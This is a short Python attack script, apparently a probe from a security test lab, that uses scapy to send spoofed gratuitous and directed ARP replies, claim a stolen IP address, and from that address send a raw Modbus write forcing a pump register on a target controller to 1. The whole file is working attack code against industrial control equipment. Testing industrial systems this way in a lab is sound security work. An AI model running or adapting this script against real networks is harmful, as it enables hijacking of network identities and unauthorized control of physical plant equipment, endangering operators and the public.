#!/usr/bin/env python3
"""Phase 2.8 IP-takeover bypass probe (runs inside the attacker container).
Announces the stolen IP at the attacker's MAC (gratuitous + directed ARP), then
opens a plaintext Modbus connection to the target FROM the stolen source IP and
issues an authorized write (FC6 pump=1). A valid write-echo response means the
plaintext/IP-trusted leg was reached.

argv: <stolen_src_ip> <target_ip>
Prints: RESULT=<reached|rejected> detail=<...>
"""
import sys, socket, time
from scapy.all import ARP, Ether, sendp, send, get_if_hwaddr, conf

SRC, TGT = sys.argv[1], sys.argv[2]
IFACE = conf.iface
MAC = get_if_hwaddr(IFACE)

# FC6 write single register: reg1 (pump) = 1, tid=1 unit=1
REQ = bytes.fromhex("000100000006010600010001")


def announce():
    # gratuitous ARP (broadcast) + directed ARP so peers map SRC -> our MAC
    try:
        sendp(Ether(src=MAC, dst="ff:ff:ff:ff:ff:ff") /
              ARP(op=2, hwsrc=MAC, psrc=SRC, pdst=SRC), iface=IFACE, verbose=0, count=2)
        send(ARP(op=2, hwsrc=MAC, psrc=SRC, hwdst="ff:ff:ff:ff:ff:ff", pdst=TGT),
             verbose=0, count=2)
    except Exception:
        pass


def main():
    announce(); time.sleep(0.3)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(6)
    try:
        s.bind((SRC, 0))
    except Exception as e:
        print(f"RESULT=rejected detail=bind_fail:{e}"); return
    try:
        s.connect((TGT, 502))
    except Exception as e:
        print(f"RESULT=rejected detail=connect_fail:{type(e).__name__}"); s.close(); return
    try:
        s.sendall(REQ)
        r = s.recv(256)
        if len(r) >= 12 and r[7] == 0x06:
            print(f"RESULT=reached detail=write_echo_{r[:12].hex()}")
        elif not r:
            print("RESULT=rejected detail=closed_no_reply")
        else:
            print(f"RESULT=rejected detail=resp_{r[:12].hex()}")
    except Exception as e:
        print(f"RESULT=rejected detail=after_connect:{type(e).__name__}")
    finally:
        s.close()


if __name__ == "__main__":
    main()
